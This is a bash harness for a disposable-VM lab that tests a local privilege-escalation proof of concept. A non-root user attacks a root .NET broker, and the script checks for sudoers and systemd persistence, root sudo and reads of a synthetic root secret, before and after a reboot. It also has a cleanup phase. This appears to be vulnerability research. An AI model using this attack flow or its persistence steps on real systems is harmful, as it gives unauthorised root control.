#!/usr/bin/env bash
# EOP-458 R2 local disposable-VM lab (Ubuntu 24.04 arm64, .NET 10.0.16).
# Phase pre:  run the attacker (non-root eop458user) against a separate root broker, the
#             most permissive exact-denylist guard, and let the R2 root hook install
#             /etc/sudoers.d/eop458r2, a systemd boot proof unit and a boot-time root broker unit.
# Phase post1/post2: run after a REAL VM stop/start; verify boot_id change, the root boot
#             unit executed attacker code as root, sudo=root, the broker auto-restarted, and
#             re-exploit through it. Phase cleanup removes everything.
set -uo pipefail

LAB="${LAB:-/home/intelligence/eop458r2lab}"
ROOT="/var/lib/eop458r2"
OUT="$ROOT/out"
EVID="$ROOT/evidence"
MEMBER="eop458user"
ROUNDS=20
SOCK="$ROOT/eop458.sock"
DOTNET="${DOTNET:-/usr/share/dotnet/dotnet}"
PHASE="${1:-pre}"

say() { echo "$@"; }

set_config() {
    local train="$1" guard="$2"
    cat > "$ROOT/config/broker-$train.json" <<EOF
{"guard":"$guard","socket":"$SOCK","root":"$ROOT","allowedSuffix":"TENANT","hookLog":"$OUT/hook-net$train.log","dotnetPath":"$DOTNET","workerDll":"$ROOT/bin/net$train/Eop458Unix.dll"}
EOF
}

stop_broker() {
    sudo -n pkill -f "$ROOT/bin/net.*/Eop458Unix.dll broker" 2>/dev/null || true
    for _ in $(seq 1 30); do
        if ! pgrep -f "$ROOT/bin/net.*/Eop458Unix.dll broker" >/dev/null 2>&1; then break; fi
        sleep 0.2
    done
    rm -f "$SOCK" 2>/dev/null || true
}

start_broker() {
    local train="$1"
    stop_broker
    rm -f "$SOCK"
    sudo -n "$DOTNET" "$ROOT/bin/net$train/Eop458Unix.dll" broker "$ROOT/config/broker-$train.json" > "$OUT/broker-$train.out" 2>&1 &
    for _ in $(seq 1 120); do
        if [ -S "$SOCK" ]; then break; fi
        sleep 0.15
    done
    say "BROKER_STARTED train=$train socket=$([ -S "$SOCK" ] && echo yes || echo no) pid=$(pgrep -f "Eop458Unix.dll broker" | head -1)"
}

run_client() {
    local train="$1" mode="$2" rounds="$3" tag="$4"
    local hook="$ROOT/share/hook/net$train/Eop458Hook.dll"
    local hooklog="$OUT/hook-net$train.log"
    local selflog="$OUT/self-hook-net$train.log"
    local outfile="$OUT/$tag-$train.txt"
    local client="$ROOT/bin/net$train/Eop458Unix.dll"
    if [[ "$mode" == "attack" || "$mode" == "post" || "$mode" == "trailing" || "$mode" == "suffixother" || "$mode" == "shape" ]]; then rm -f "$hooklog"; fi
    if [[ "$mode" == "self" ]]; then rm -f "$selflog"; fi
    rm -f "$outfile"
    sudo -n -u "$MEMBER" -H env DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 "$DOTNET" "$client" client "$mode" "$rounds" "$outfile" "$hook" "$hooklog" "$selflog" "$DOTNET" "$client" "$SOCK" > "$OUT/$tag-$train.stdout.txt" 2>&1
    local rc=$?
    say "CLIENT tag=$tag mode=$mode train=$train exit=$rc"
    if [ -f "$outfile" ]; then
        while IFS= read -r line; do say "RESULT train=$train arm=$tag $line"; done < "$outfile"
    else
        say "CLIENT_OUTPUT_MISSING tag=$tag train=$train"
        cat "$OUT/$tag-$train.stdout.txt" 2>/dev/null || true
    fi
    return 0
}

count_sudo_root() {
    local n="$1" ok=0 out
    for _ in $(seq 1 "$n"); do
        out="$(sudo -n -u "$MEMBER" sudo -n id 2>/dev/null || true)"
        if echo "$out" | grep -q 'uid=0(root)'; then ok=$((ok+1)); fi
    done
    echo "$ok"
}

count_root_read() {
    local n="$1" ok=0 out
    for _ in $(seq 1 "$n"); do
        out="$(sudo -n -u "$MEMBER" sudo -n cat /root/eop458-root-secret.txt 2>/dev/null || true)"
        if echo "$out" | grep -q 'SYNTH-EOP458-ROOT'; then ok=$((ok+1)); fi
    done
    echo "$ok"
}

cleanup() {
    sudo -n systemctl stop eop458r2-broker.service eop458r2-boot.service 2>/dev/null || true
    sudo -n systemctl disable eop458r2-broker.service eop458r2-boot.service 2>/dev/null || true
    stop_broker
    sudo -n rm -f /etc/sudoers.d/eop458r2 /etc/sudoers.d/eop458direct /root/eop458-root-secret.txt /root/eop458-hook-wrote.txt /root/eop458r2-boot-proof.txt 2>/dev/null || true
    sudo -n rm -f /etc/systemd/system/eop458r2-boot.service /etc/systemd/system/eop458r2-broker.service /etc/systemd/system/multi-user.target.wants/eop458r2-boot.service /etc/systemd/system/multi-user.target.wants/eop458r2-broker.service 2>/dev/null || true
    sudo -n systemctl daemon-reload 2>/dev/null || true
    if id "$MEMBER" >/dev/null 2>&1; then sudo -n userdel -r "$MEMBER" >/dev/null 2>&1 || true; fi
    sudo -n rm -rf "$ROOT" /var/lib/eop458r2-share 2>/dev/null || true
    say "CLEANUP user_exists=$([ "$(id "$MEMBER" >/dev/null 2>&1; echo $?)" = "0" ] && echo True || echo False) sudoers=$(sudo -n test -f /etc/sudoers.d/eop458r2 && echo True || echo False) root_secret=$(sudo -n test -f /root/eop458-root-secret.txt && echo True || echo False) hook_wrote=$(sudo -n test -f /root/eop458-hook-wrote.txt && echo True || echo False) bootproof=$(sudo -n test -f /root/eop458r2-boot-proof.txt && echo True || echo False) bootunit=$(sudo -n test -f /etc/systemd/system/eop458r2-boot.service && echo True || echo False) brokerunit=$(sudo -n test -f /etc/systemd/system/eop458r2-broker.service && echo True || echo False) dir_exists=$([ -d "$ROOT" ] && echo True || echo False) member_dir_exists=$([ -d "/home/$MEMBER" ] && echo True || echo False)"
}

if [ "$PHASE" = "cleanup" ]; then
    cleanup
    exit 0
fi

if [ "$PHASE" = "pre" ]; then
    say "=== BUILD ==="
    "$DOTNET" --info 2>&1 | sed -n '1,35p'
    sudo -n rm -rf "$ROOT"
    sudo -n mkdir -p "$ROOT"
    sudo -n chown "$(id -u):$(id -g)" "$ROOT"
    mkdir -p "$ROOT/bin" "$ROOT/config" "$ROOT/out" "$ROOT/share/hook/net10" "$ROOT/evidence"
    chmod 755 "$ROOT" "$ROOT/bin" "$ROOT/config" "$ROOT/share" "$ROOT/share/hook" "$ROOT/share/hook/net10"
    chmod 777 "$ROOT/out"
    "$DOTNET" publish "$LAB/Eop458Unix/Eop458Unix.csproj" -c Release -f net10.0 -p:TargetFrameworks=net10.0 --self-contained false -o "$ROOT/bin/net10" 2>&1 | tail -3
    "$DOTNET" publish "$LAB/Eop458Hook/Eop458Hook.csproj" -c Release -f net10.0 -p:TargetFrameworks=net10.0 --self-contained false -o "$ROOT/share/hook/net10" 2>&1 | tail -3
    if [ ! -f "$ROOT/bin/net10/Eop458Unix.dll" ] || [ ! -f "$ROOT/share/hook/net10/Eop458Hook.dll" ]; then say BUILD_FAILED; exit 1; fi
    say 'BUILD_OK'
    say "RUNTIME=$("$DOTNET" --list-runtimes | grep Microsoft.NETCore.App)"

    say '=== SETUP ==='
    if id "$MEMBER" >/dev/null 2>&1; then sudo -n userdel -r "$MEMBER" >/dev/null 2>&1 || true; fi
    sudo -n useradd -m -s /bin/bash "$MEMBER"
    say "MEMBER=$(id "$MEMBER")"
    echo -n 'SYNTH-EOP458-ROOT-7d3a' | sudo -n tee /root/eop458-root-secret.txt >/dev/null
    sudo -n chmod 600 /root/eop458-root-secret.txt
    sudo -n rm -f /root/eop458-hook-wrote.txt /etc/sudoers.d/eop458r2 /root/eop458r2-boot-proof.txt
    sudo -n rm -f /etc/systemd/system/eop458r2-boot.service /etc/systemd/system/eop458r2-broker.service 2>/dev/null || true
    sudo -n systemctl daemon-reload 2>/dev/null || true
    say "BOOT_ID_BEFORE=$([ -r /proc/sys/kernel/random/boot_id ] && cat /proc/sys/kernel/random/boot_id)"

    pre_sudo="$(for _ in 1 2 3 4 5; do if sudo -n -u "$MEMBER" sudo -n id >/dev/null 2>&1; then :; else echo x; fi; done | wc -l | tr -d ' ')"
    say "PRE_SUDO_DENIED=$pre_sudo/5"

    set_config 10 'denyexact'
    start_broker 10
    run_client 10 'allowed' "$ROUNDS" 'allowed'
    run_client 10 'plain' "$ROUNDS" 'plain'
    run_client 10 'fixed' "$ROUNDS" 'fixed'
    run_client 10 'attack' "$ROUNDS" 'attack'
    run_client 10 'trailing' 10 'trailing'
    run_client 10 'self' 5 'self'
    stop_broker
    run_client 10 'direct' 5 'direct'
    hooklog="$OUT/hook-net10.log"
    hooklines=$([ -f "$hooklog" ] && wc -l < "$hooklog" | tr -d ' ' || echo 0)
    sudoers=$(sudo -n test -f /etc/sudoers.d/eop458r2 && echo True || echo False)
    sudoers_content=$(sudo -n cat /etc/sudoers.d/eop458r2 2>/dev/null | tr '\n' ' ' || true)
    rootwrote=$(sudo -n test -f /root/eop458-hook-wrote.txt && echo True || echo False)
    bootunit=$(sudo -n test -f /etc/systemd/system/eop458r2-boot.service && echo True || echo False)
    brokerunit=$(sudo -n test -f /etc/systemd/system/eop458r2-broker.service && echo True || echo False)
    bootenable=$(sudo -n systemctl is-enabled eop458r2-boot.service 2>/dev/null || true)
    brokerenable=$(sudo -n systemctl is-enabled eop458r2-broker.service 2>/dev/null || true)
    post_sudo="$(count_sudo_root 5)"
    post_read="$(count_root_read 5)"
    say "EXTERNAL hookLogLines=$hooklines sudoers=$sudoers sudoersContent=$sudoers_content rootWrote=$rootwrote bootUnitFile=$bootunit brokerUnitFile=$brokerunit bootEnabled=$bootenable brokerEnabled=$brokerenable postSudoRoot=$post_sudo/5 postRootRead=$post_read/5"
    say "BROKER_UNIT_CONTENT:"
    sudo -n cat /etc/systemd/system/eop458r2-broker.service 2>/dev/null | sed -n '1,20p' | sed 's/^/UNIT | /'
    say "BROKER_ACTIVE_BEFORE_REBOOT=$(sudo -n systemctl is-active eop458r2-broker.service 2>/dev/null || true)"
    # cleanup only the broker process for the reboot; persistence units and files remain
    stop_broker
    say "BOOT_ID_SAVED=$(cat /proc/sys/kernel/random/boot_id)"
    say 'PRE_DONE'
    exit 0
fi

# post phases
say "=== $PHASE ==="
cur_boot=$(cat /proc/sys/kernel/random/boot_id)
say "BOOT_ID_NOW=$cur_boot"
say "BOOT_ID_STATE=$(cat "$ROOT/out/pre-boot-id" 2>/dev/null || echo missing)"
say "SUDO_AFTER_REBOOT=$(count_sudo_root 5)/5"
say "ROOT_READ_AFTER_REBOOT=$(count_root_read 5)/5"
say "BOOT_UNIT_ENABLED=$(sudo -n systemctl is-enabled eop458r2-boot.service 2>/dev/null || true) BOOT_UNIT_ACTIVE=$(sudo -n systemctl is-active eop458r2-boot.service 2>/dev/null || true)"
say "BROKER_UNIT_ENABLED=$(sudo -n systemctl is-enabled eop458r2-broker.service 2>/dev/null || true) BROKER_UNIT_ACTIVE=$(sudo -n systemctl is-active eop458r2-broker.service 2>/dev/null || true)"
say "BROKER_PROCS=$(pgrep -af 'Eop458Unix.dll broker' | tr '\n' ';' || true) SOCKET=$([ -S "$SOCK" ] && echo yes || echo no)"
if sudo -n test -f /root/eop458r2-boot-proof.txt; then
    say "BOOT_PROOF_BEGIN"
    sudo -n cat /root/eop458r2-boot-proof.txt | sed 's/^/BOOT_PROOF | /'
    say "BOOT_PROOF_END"
else
    say "BOOT_PROOF_MISSING"
fi
if [ -S "$SOCK" ]; then
    run_client 10 'post' 5 "reexploit-$PHASE"
fi
say "SUDO_AFTER_REEXPLOIT=$(count_sudo_root 5)/5"
say "${PHASE}_DONE"
